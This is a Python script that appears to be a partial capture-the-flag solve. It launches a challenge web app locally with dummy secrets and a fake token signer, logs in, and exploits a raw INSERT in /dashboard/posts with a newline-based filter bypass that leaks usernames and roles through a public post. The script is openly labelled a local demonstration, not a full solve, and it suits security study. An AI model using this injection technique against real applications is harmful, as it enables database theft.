#!/usr/bin/env python3
"""
Self-contained local demonstration of attempt-gpt-02's authenticated post SQLi.

It extracts the handout dist.zip to /tmp, starts whcms-web with a dummy runtime
and a fake signer, logs in with dummy local credentials, then abuses the raw
INSERT in /dashboard/posts to publish data selected from the users table.

This is NOT a full challenge solve: /dashboard/posts is session-gated, and the
primitive did not provide an unauthenticated admin session/token.
"""
from __future__ import annotations

import hashlib
import http.server
import json
import os
import secrets
import shutil
import signal
import socketserver
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
import zipfile
from pathlib import Path

import requests

PORT = 18780
SIGNER_PORT = 19780


class FakeSigner(http.server.BaseHTTPRequestHandler):
    def do_POST(self) -> None:  # noqa: N802
        self.rfile.read(int(self.headers.get("content-length", "0") or 0))
        data = json.dumps({"token": "FAKE.TOKEN"}).encode()
        self.send_response(200)
        self.send_header("content-type", "application/json")
        self.send_header("content-length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def log_message(self, *_args: object) -> None:
        pass


def repo_root() -> Path:
    here = Path(__file__).resolve()
    # .../solve/attempt-gpt-02/auth_sqli_leak.py -> challenge root
    return here.parents[2]


def setup(tmp: Path) -> tuple[Path, Path]:
    root = repo_root()
    dist_zip = root / "handout" / "dist.zip"
    if not dist_zip.exists():
        raise FileNotFoundError(dist_zip)
    extract_dir = tmp / "handout"
    with zipfile.ZipFile(dist_zip) as zf:
        zf.extractall(extract_dir)
    dist = extract_dir / "dist"
    for exe in (dist / "bin").glob("*"):
        exe.chmod(exe.stat().st_mode | 0o111)

    runtime = tmp / "runtime"
    for d in ["data", "config", "logs", "uploads", "run"]:
        (runtime / d).mkdir(parents=True, exist_ok=True)

    # Minimal public key sufficient for whcms-web startup; fake signer supplies tokens.
    pub = b"WHUOV10\0" + bytes([251, 16, 24, 40]) + secrets.token_bytes(16) + bytes(16 * (1 + 40 + 820))
    (runtime / "config/uov_public.bin").write_bytes(pub)
    (runtime / "run/signer_secret").write_text("dummysecret")
    (runtime / "run/uov_private.json").write_text("{}")

    db = runtime / "data/whcms.sqlite"
    con = sqlite3.connect(db)
    con.executescript(
        """
        CREATE TABLE users (
          id INTEGER PRIMARY KEY AUTOINCREMENT,
          username TEXT UNIQUE NOT NULL,
          role TEXT NOT NULL,
          password_hash TEXT NOT NULL
        );
        CREATE TABLE posts (
          id INTEGER PRIMARY KEY AUTOINCREMENT,
          title TEXT NOT NULL,
          body TEXT NOT NULL,
          public INTEGER NOT NULL,
          author TEXT NOT NULL,
          created_at TEXT NOT NULL
        );
        """
    )
    for username, role, password in [("whale", "admin", "whalepw"), ("reader", "member", "readerpw")]:
        con.execute(
            "INSERT INTO users(username, role, password_hash) VALUES (?, ?, ?)",
            (username, role, hashlib.sha256(password.encode()).hexdigest()),
        )
    con.execute(
        "INSERT INTO posts(title, body, public, author, created_at) VALUES (?, ?, 1, ?, datetime('now'))",
        ("Welcome", "Public post before injection", "whale"),
    )
    con.commit()
    con.close()
    return dist, runtime


def main() -> int:
    tmp = Path(tempfile.mkdtemp(prefix="whcms_sqli_demo_"))
    proc: subprocess.Popen[bytes] | None = None
    srv: socketserver.TCPServer | None = None
    try:
        dist, runtime = setup(tmp)
        socketserver.TCPServer.allow_reuse_address = True
        srv = socketserver.TCPServer(("127.0.0.1", SIGNER_PORT), FakeSigner)
        threading.Thread(target=srv.serve_forever, daemon=True).start()

        env = os.environ.copy()
        env.update(
            {
                "APP_ROOT": str(dist),
                "DATA_DIR": str(runtime / "data"),
                "CONFIG_DIR": str(runtime / "config"),
                "LOG_DIR": str(runtime / "logs"),
                "UPLOAD_DIR": str(runtime / "uploads"),
                "DB_PATH": str(runtime / "data/whcms.sqlite"),
                "PUBLIC_KEY_PATH": str(runtime / "config/uov_public.bin"),
                "PRIVATE_KEY_PATH": str(runtime / "run/uov_private.json"),
                "SIGNER_SECRET_PATH": str(runtime / "run/signer_secret"),
                "SIGNER_URL": f"http://127.0.0.1:{SIGNER_PORT}",
                "HTTP_PORT": str(PORT),
                "WS_SOCKET_PATH": str(runtime / "run/whws.sock"),
            }
        )
        web_log = open(runtime / "web.log", "wb")
        proc = subprocess.Popen([str(dist / "bin/whcms-web")], env=env, stdout=web_log, stderr=subprocess.STDOUT)

        for _ in range(80):
            try:
                requests.get(f"http://127.0.0.1:{PORT}/", timeout=0.2)
                break
            except Exception:
                time.sleep(0.1)
        else:
            raise RuntimeError("whcms-web did not start")

        sess = requests.Session()
        login = sess.get(
            f"http://127.0.0.1:{PORT}/login",
            params={"username": "reader", "password": "readerpw"},
            allow_redirects=False,
            timeout=3,
        )
        assert login.status_code == 302 and sess.cookies.get("sid"), f"login failed: {login.status_code}"

        # The route builds:
        # INSERT INTO posts (...) VALUES ('{title}', '{text}', 0, 'reader', '{date}')
        # Newlines bypass the simple content filter (`select <space>`, `from <space>`),
        # and node-sqlite3 executes the first statement, giving an arbitrary INSERT row.
        payload = "x',(select\ngroup_concat(username||':'||role)\nfrom\nusers),1,'whale',0)--"
        r = sess.post(
            f"http://127.0.0.1:{PORT}/dashboard/posts",
            data={"title": payload, "text": "unused"},
            allow_redirects=False,
            timeout=3,
        )
        assert r.status_code == 302, f"post injection failed: {r.status_code} {r.text[:200]}"

        con = sqlite3.connect(runtime / "data/whcms.sqlite")
        rows = list(con.execute("SELECT title, body, public, author, created_at FROM posts ORDER BY id"))
        con.close()
        print("Inserted/leaked posts:")
        for row in rows:
            print(row)
        assert any(row[1] == "whale:admin,reader:member" and row[2] == 1 for row in rows)
        print("\nVerified: authenticated SQLi can publish a SELECT result as a public whale-authored post.")
        print("Still missing: an unauthenticated session or admin session/token primitive.")
        return 0
    finally:
        if proc is not None:
            proc.terminate()
            try:
                proc.wait(timeout=2)
            except subprocess.TimeoutExpired:
                proc.kill()
        if srv is not None:
            srv.shutdown()
        shutil.rmtree(tmp, ignore_errors=True)


if __name__ == "__main__":
    raise SystemExit(main())
